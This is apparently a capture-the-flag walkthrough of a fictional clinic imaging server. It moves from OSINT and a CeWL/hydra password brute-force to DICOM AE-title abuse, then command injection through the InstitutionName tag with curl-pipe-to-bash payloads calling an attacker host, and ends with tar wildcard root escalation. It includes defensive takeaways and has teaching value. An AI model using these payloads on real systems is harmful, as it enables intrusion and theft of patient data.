# TryHackMe AoC 2026 — Side Quest 3: Doctor's Orders

**A walkthrough: from public forum posts to a cracked login, a leaked DICOM console, and root on a clinic imaging server.**

> Written up for educational purposes after completing the room on an authorised TryHackMe target. In line with the room's write-up policy, the final flag values, the AE title, and the cracked password are redacted. Every technique, tool, and command needed to reproduce the solve is included.

## Scenario

Someone is quietly extorting the town GP, Dr. Will Wellby, and pulling patient imaging studies off the Cypher Creek Medical Centre's systems. Sheriff Hashley wants to know who's behind it, how they got in, and whether the same path can be used to get in ourselves.

We start with nothing but a target IP and access to the in-game web portal, **The CypherCreek Cyberspace**, running on port 8080.

## Solve path overview

| # | Stage | Technique |
|---|-------|-----------|
| 1 | Identify the attacker | OSINT across the portal's fake social sites |
| 2 | Crack his reused password | Scrape his posts, build a wordlist, mangle with years, brute-force |
| 3 | Recover the AE title | Private DMs lead to a leaked photo of the DICOM console |
| 4 | Get into the PACS | C-ECHO with the stolen AE titles against a `dcmtk` `storescp` |
| 5 | Foothold → `user.txt` | Command injection via a DICOM tag (`InstitutionName`) |
| 6 | Root → `root.txt` | `tar` wildcard injection in a root cron job |

---

## 1. Recon and OSINT

An initial scan of the target turns up three interesting services:

- **22/tcp** — SSH, public-key only (a dead end for now)
- **8080/tcp** — the web portal
- **11112/tcp** — an unusual service, which turns out to be **DICOM**, the standard protocol used to transfer medical imaging data between systems. That port is effectively the front door of the clinic's imaging network.

The portal itself is built from parody versions of real social platforms. Digging through the **Town Cryer** forum turns up a user who doesn't fit — self-described as an "independent contractor" with an interest in "other people's business" and a habit of describing night walks down Clinic Road. Running his handle through the portal's built-in **Handle Hunter** search tool confirms he's active on a fitness-tracking clone too, where his logged routes trace the same street, night after night.

There's a fourth site, a Facebook-style clone called **PeakBook**, that Handle Hunter can't reach — it's members-only and not searchable. That's clearly where the real conversation is happening, which makes it the next target.

## 2. Cracking a reused password

The forum basically hands over the methodology itself. In a thread about password managers, one user walks through exactly how he cracked someone else's login: scrape a person's own public posts into a wordlist, run it through a mangler, and brute-force their account — because people tend to reuse a favorite word with a year tacked on the end. Our suspect, in the same thread, confidently claims he's used one login everywhere for years and never written it down.

Between his posts, a detail slips out: an old pet was named after his favorite dessert. Combined with the "_84" in his handle, that's enough to build a targeted wordlist.

```bash
# Scrape words from the suspect's public forum posts
cewl -d 2 -m 3 --lowercase -w words.txt http://TARGET:8080/towncryer/

# Mangle the harvested words: capitalize, append likely years (2-digit and 4-digit),
# plus common suffixes like !, 1, 123

# Brute-force the PeakBook login with the mangled list
hydra -L users.txt -P mangled.txt TARGET -s 8080 -f \
  http-post-form "/peakbook/:login=^USER^&password=^PASS^:Incorrect email/username or password"
```

Hydra returns a hit: a capitalized dessert name followed by the pet's birth year.

## 3. Looting the private messages

Logging into PeakBook with the cracked credentials unmasks the suspect's real name — a fairly on-the-nose pun once you say it out loud — and his bio reads like a confession: discreet, gets things done, doesn't ask questions.

More importantly, he's connected to Dr. Will Wellby, and their private message thread is the entire extortion scheme laid out in writing. The attacker instructs the doctor to walk to the X-ray console, open its DICOM destination settings, and photograph the entire screen without cropping anything — and the doctor complies, attaching a photo of the console in his reply.

That screenshot of the **RadiantView** modality console contains everything needed to talk to the clinic's PACS (Picture Archiving and Communication System, built on **Orthanc** in this case):

- Destination (Called) AE Title — the credential we need, redacted here
- Destination host and port
- The local/calling AE title and station name already configured on that console

**Answer 1 (AE Title):** redacted — this is the exact string the PACS checks before it will accept a connection at all.

## 4. Getting into the PACS

In DICOM, an **AE title** (Application Entity title) functions like a named allow-list entry — a device will reject any association that doesn't present the Called AE Title it expects, with an explicit "Called AE Title not recognized" error. With both AE titles in hand from the leaked screenshot, a simple connectivity test succeeds immediately:

```bash
echoscu TARGET 11112 -aet HAYWRD_XR1 -aec <STOLEN_AE_TITLE>
# Association Accepted
# Received Echo Response (Status: Success)
```

Probing further shows the server identifies itself as an OFFIS DICOM Toolkit (`dcmtk`) build, and it aborts the connection the moment a C-FIND, C-GET, or C-MOVE request is attempted — but C-ECHO and C-STORE both work fine. That fingerprint means this is a **storage receiver** (`storescp`): it can only be pushed files to, not queried. The way in is to send it something malicious, not to pull data out of it.

## 5. Foothold: command injection via a DICOM tag

A `storescp` instance that's configured to execute a command on every received file (`--exec-on-reception`) is a well-known RCE pattern if any of that command is built from attacker-controlled DICOM metadata. The approach is to craft minimal DICOM Secondary Capture files, each carrying a shell-injection payload in a different metadata tag, and send them one at a time to see which tag triggers a callback.

```python
# Example: planting a payload in the InstitutionName tag (0008,0080)
payload = "x;curl -s http://ATTACKER:8000/HIT_InstitutionName;"
ds.InstitutionName = payload
```

```bash
storescu -aec <STOLEN_AE_TITLE> -aet HAYWRD_XR1 TARGET 11112 injected.dcm
```

A listener on the attacker-controlled host catches the callback from the `InstitutionName` field specifically — confirming it's being dropped straight into an unquoted shell command on the server. From there, a fetch-and-execute payload reads the user flag directly:

```python
ds.InstitutionName = "x;curl -s http://ATTACKER:8000/run|bash;"
# the served script runs: id; whoami; cat <path to user flag>
```

The response confirms code execution as the service account running the PACS software (`orthanc`), and includes the contents of `user.txt`.

**Answer 2 (`user.txt`):** redacted — captured as the `orthanc` service user.

## 6. Privilege escalation: `tar` wildcard injection

Poking around as `orthanc` turns up a root-owned cron entry that runs a backup script every five minutes:

```bash
# /etc/cron.d/orthanc-backup
*/5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh >/dev/null 2>&1
```

```bash
# backup-archive.sh
cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```

The archive directory itself is writable by `orthanc`, and the script uses a bare `*` glob as the file list for `tar`. That's the classic **tar wildcard injection** (a well-documented GTFOBins technique): if you can plant filenames in that directory that look like `tar` command-line flags, the shell's glob expansion hands them straight to `tar` as arguments — including flags that make `tar` execute a command of your choosing.

```bash
cd /var/lib/orthanc/archive

cat > exploit.sh <<'EOF'
cp /root/root.txt /var/lib/orthanc/archive/root_flag.txt
chmod 644 root_flag.txt
EOF
chmod +x exploit.sh

touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh exploit.sh'
```

On the next cron run, `tar` picks up the two specially-named files as flags, honors `--checkpoint-action`, and executes `exploit.sh` — as root — copying the root flag out to a world-readable location.

**Answer 3 (`root.txt`):** redacted — full root on the target.

---

## A gotcha worth noting

The DICOM server accepts a C-FIND / C-GET / C-MOVE association request during negotiation but aborts as soon as an actual query is sent. Don't mistake "association accepted" for "query supported" — the real signal is the server's self-reported identity (`dcmtk`) combined with which verbs actually complete (C-ECHO, C-STORE only). That combination is what tells you you're dealing with a push-only storage receiver, not a queryable archive.

## Takeaways

- **Your own public posts are a wordlist.** Scraping someone's writing with a tool like CeWL and mangling it with likely years is enough to break a lot of "unique" reused passwords. A capitalized sentimental word plus a meaningful year is an extremely common human pattern.
- **OSINT chains compound.** Each platform here only became useful once the previous one was cracked: forum → username correlation → cracked social login → leaked screenshot → stolen protocol credential.
- **DICOM access controls are allow-listing, not authentication.** AE titles gate connections, but they're not secrets by design — anyone who can see a configuration screen can see them, and a receiver that executes commands based on tag content turns "just metadata" into remote code execution.
- **Never trust input at a protocol boundary.** `InstitutionName` and friends are attacker-controlled the moment they come from an untrusted modality; they should never reach a shell unsanitized.
- **Avoid bare globs with `tar` in writable directories.** `tar czf out.tgz *` lets filenames be interpreted as options. Use `tar czf out.tgz --` with an explicit file list instead.
